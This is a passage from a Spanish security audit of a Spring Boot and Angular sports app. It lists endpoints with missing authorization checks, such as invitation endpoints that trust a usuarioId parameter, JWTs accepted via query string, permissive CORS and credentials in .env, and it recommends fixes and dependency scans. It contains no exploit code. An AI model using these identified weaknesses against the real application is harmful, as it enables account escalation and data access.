| `/deportes` | POST/PUT/DELETE | auth | `ADMIN_SISTEMA` | `@Valid` | — | OK |
| `/tipos-estadistica/*` | GET/POST/PUT/DELETE | auth | **ninguno** | `@Valid` | — | **BFLA medio** — debería ser ADMIN_SISTEMA o admin de la competición que use ese deporte |
| `/estadisticas` | POST | auth | (en service) | `@Valid` | — | OK (RBAC en service) |
| `/estadisticas/jugador/{jugadorId}*` | GET | auth | ninguno | — | — | S-6 |
| `/estadisticas/competicion/{competicionId}/...` | GET | auth | ninguno | — | — | S-6 |
| `/notificaciones` | GET | auth | (principal) | RequestParam | sí | OK |
| `/notificaciones/{id}/leer` | PATCH | auth | (principal — service valida) | — | — | OK |
| `/notificaciones/leer-todas` | PATCH | auth | (principal) | — | — | OK |
| `/notificaciones/stream` | GET | auth (incl. ?token=) | (principal) | — | — | **S-8** |
| `/notificaciones/{id}` | DELETE | auth | (principal — service valida) | — | — | OK |
| `/notificaciones/leidas` | DELETE | auth | (principal) | — | — | OK |
| `/conversaciones` | GET | auth | (principal) | — | — | OK |
| `/conversaciones/{id}/mensajes` | GET | auth | (service valida pertenencia) | — | sí | OK |
| `/conversaciones` | POST | auth | (principal) | `@Valid` | — | OK |
| `/conversaciones/{id}/mensajes` | POST | auth | (service valida) | `@Valid` (size 2000) | — | OK |
| `/conversaciones/{id}/leer` | PATCH | auth | (service valida) | — | — | OK |
| `/imagenes/upload` | POST | auth | ninguno | content-type whitelist + size 5MB | — | **S-14** |
| `/invitaciones` | POST | auth | `puedeInvitar` | `@Valid` | — | OK |
| `/invitaciones/pendientes` | GET | auth | **ninguno** | RequestParam usuarioId | — | **S-16 (CRÍTICO escalada)** |
| `/invitaciones/enviadas` | GET | auth | **ninguno** | RequestParam usuarioId | — | **S-16** |
| `/invitaciones/competicion/{competicionId}` | GET | auth | **ninguno** | path | — | BFLA medio |
| `/invitaciones/{token}/aceptar` | PUT | auth | **ninguno** | RequestParam usuarioId | — | **S-16 (CRÍTICO escalada)** |
| `/invitaciones/{token}/rechazar` | PUT | auth | **ninguno** | RequestParam usuarioId | — | **S-16** |
| `/jugadores/{jugadorId}/solicitudes-vinculacion` | POST | auth | `puedeGestionarPlantilla` | `@Valid` | — | OK |
| `/jugadores/{jugadorId}/solicitudes-vinculacion/auto` | POST | auth | `isAuthenticated` | `@Valid` | — | OK (service valida ownership) |
| `/solicitudes-vinculacion/{id}/(aceptar\|rechazar)` | POST | auth | `isAuthenticated` | — | — | OK (service valida) |
| `/solicitudes-vinculacion/pendientes` | GET | auth | (principal) | — | — | OK |
| `/logs/competicion/{competicionId}` | GET | auth | `isAdminCompeticion` | — | sí | OK |
| `/logs/usuario/{usuarioId}` | GET | auth | `ADMIN_SISTEMA or principal.id == usuarioId` | — | sí | OK |
| `/logs/entidad/{entidad}/{entidadId}` | GET | auth | `isAuthenticated` | — | — | **S-7** |

---

## Apéndice B — Configuración revisada

### `application.properties`
- ✅ Variables de entorno externas (`${...}`) bien usadas.
- ✅ Multipart 5MB configurado.
- ✅ Mail config con StartTLS.
- 🔴 `ddl-auto=update` (S-9).
- 🔴 `show-sql=true` + `format_sql=true` (S-9).
- 🔴 `logging.level.*=DEBUG` (S-9, S-30).
- 🔴 No hay perfiles `application-dev.properties` / `application-prod.properties`.

### `.env`
- 🔴 Contiene credenciales reales (S-2).
- ✅ Cubierto por `.gitignore`.
- ⚠️ `MAIL_USERNAME` y `MAIL_PASSWORD` vacíos — `recuperar-password` no funciona en este entorno.
- ⚠️ Cloudinary no aparece en `.env` (sí en `.env.example`) → uploads fallarán hasta que se rellene.

### `SecurityConfig.java`
- ✅ CSRF deshabilitado (correcto para REST + JWT stateless).
- ✅ Sesiones STATELESS.
- ✅ JWT filter antes del UsernamePasswordAuthenticationFilter.
- ✅ `EntryPoint` 401.
- ✅ BCrypt password encoder.
- ✅ `@EnableMethodSecurity` para `@PreAuthorize`.
- 🟠 CORS demasiado permisivo (`localhost:*`) — S-22.
- 🟡 `Authorization` expuesto en headers (necesario para refresh, pero documentar).
- 🔴 Faltan headers de seguridad (HSTS/X-Frame/CSP) — S-25.
- 🔴 No hay perfil `prod` específico.

### `JwtAuthenticatorFilter.java`
- ✅ Construye principal directamente del JWT (sin BD por petición).
- ✅ Acepta header Bearer y cookie HttpOnly.
- 🔴 Acepta `?token=` para `/*/stream` — S-8.
- 🟡 Catch genérico — S-23.
- 🟡 No revoca el contexto si se mete un token de un usuario desactivado (los claims no incluyen `activo`; aunque BD valide en login, el JWT vive 15 min después de la desactivación).

### `CorsConfig.java`
- 🟡 Filtro duplicado con `SecurityConfig.corsConfigurationSource()` — S-22.
- 🟠 `startsWith("http://localhost")` permite cualquier puerto local — S-22.

### `JwtService.java`
- ✅ HS512 con clave decodificada Base64.
- ✅ `verifyWith(getSignInKey()).parseSignedClaims(token)` — verificación implícita de firma y algoritmo (jjwt 0.12.x usa el algoritmo declarado en header pero rechaza si no es compatible con la clave: HS512 con clave de 64 bytes correctamente).
- ✅ `Jwts.SIG.HS512` explícito al firmar.
- ✅ Extrae claims tipados (no usa `claims.get(name)` sin cast).
- 🟡 Sin claim `iss`/`aud` para validar emisor.
- 🟡 La clave HS512 al ser **simétrica** es trivialmente abusable si se filtra. Considerar migrar a RS256 (asimétrico) en una iteración futura para que el frontend pueda verificar firma con clave pública sin riesgo.

### `pom.xml`
- ✅ Spring Boot 4.0.2 (última estable).
- ✅ JJWT 0.12.6 (sin CVE conocido a la fecha).
- ✅ MapStruct 1.6.3.
- ✅ Cloudinary 2.0.0.
- ✅ `mysql-connector-j` runtime.
- 🟠 `spring-boot-devtools` aunque optional/runtime — S-10.
- ⚠️ Sin `spring-boot-starter-actuator`, lo cual es positivo aquí (no expone /actuator inadvertidamente) — pero conviene agregarlo con seguridad para health checks.

### `package.json`
- ✅ Angular 21.2 (última stable).
- ✅ TypeScript 5.9.
- ✅ FullCalendar 6.1 (sin CVE público).
- ✅ Tailwind 4.2 + DaisyUI 5.5.
- ⚠️ Sin paquetes obviamente vulnerables a esta fecha. Recomendado ejecutar `npm audit` periódicamente.
- ⚠️ Sin lockfile auditado adjunto al informe.

---

## Apéndice C — Dependencias auditadas

### Backend (`pom.xml`) — top dependencies y CVEs conocidos

| Dependencia | Versión | CVE/Notas |
|---|---|---|
| spring-boot-starter-parent | 4.0.2 | Última estable mayo 2026. Sin CVE crítico. |
| spring-boot-starter-security | (managed) | Hereda Spring Security 6.5+; sin CVE crítico abierto. |
| spring-boot-starter-data-jpa | (managed) | Hibernate ORM 6.6+. Sin CVE crítico. |
| spring-boot-starter-mail | (managed) | Jakarta Mail. Sin CVE actualmente. |
| jjwt-api / jjwt-impl / jjwt-jackson | 0.12.6 | Sin CVE; revisar 0.12.7+ si publican. |
| mysql-connector-j | (managed by Spring Boot) | Verificar versión >= 8.4.0 (CVEs antiguos en 8.0.x). |
| cloudinary-http5 | 2.0.0 | Reciente (2024-2025); sin CVE público. |
| mapstruct | 1.6.3 | Sin CVE. |
| lombok | 1.18.38 | Sin CVE. |
| spring-boot-devtools | (managed) | **No usar en prod** — S-10. |
| testcontainers | 1.20.4 | Solo test, OK. |
| h2 | (test) | Solo test, OK. |

**Acción recomendada:** ejecutar OWASP Dependency-Check (`mvn org.owasp:dependency-check-maven:check`) con `nvdApiKey` y revisar el report mensualmente.

### Frontend (`package.json`) — top dependencies

| Dependencia | Versión | Notas |
|---|---|---|
| @angular/core, common, router, ... | 21.2.x | Última stable. |
| @fullcalendar/* | 6.1.20 | OK. Algunas versiones antiguas (5.x) tenían XSS en eventos custom; 6.1.x clean. |
| rxjs | 7.8.0 | Última estable. |
| tailwindcss | 4.2.2 | Build-time, sin runtime risk. |
| daisyui | 5.5.19 | CSS, sin runtime risk. |
| typescript | 5.9.2 | Sin CVE. |

**Acción recomendada:** `npm audit --omit=dev` periódico. Activar dependabot en GitHub.

---

## Verificación final
- ✅ Stack memorizado verificado contra CONTEXTO/DECISIONES (Spring Boot 4.0.2, Java 21, Angular 21.2, JJWT 0.12.6, Cloudinary, MySQL hosting compartido).
- ✅ Decisiones D17–D26 contextualizadas: D18 (SSE `?token=` → S-8), D19 (Cloudinary upload → S-14), D22 (codigoInvitacion → S-12), D24 (auditoría bloqueante para usuarios reales → veredicto 🔴).
- ✅ Cada hallazgo tiene vector de ataque concreto (curl/payload/secuencia).
- ✅ Cada propuesta tiene código de mitigación específico.
- ✅ Severidad asignada por impacto × probabilidad.
- ✅ Plan de acción separa **bloqueantes pre-lanzamiento** (10 ítems) del resto.
- ✅ Inventario completo de endpoints en Apéndice A.
- ✅ Sin duplicados (S-3 explicita matiz de S-1; S-13 destaca impacto operacional de S-1).

**Próximos pasos sugeridos para Mario:**
1. **NO abrir a usuarios reales** hasta resolver S-1 a S-7, S-15, S-16. Son fixes pequeños individualmente (XS-S cada uno) y suman ~1-2 días.
2. **Rotar inmediatamente** `JWT_SECRET` y password de la BD hosting compartido (S-2). Esto invalida sesiones — está bien, pre-release.
3. Tras los bloqueantes, abordar el bloque "Importante" antes de pruebas con usuarios sensibles (mensajería, datos personales reales).
4. Establecer `npm audit` y `dependency-check` como tarea recurrente.
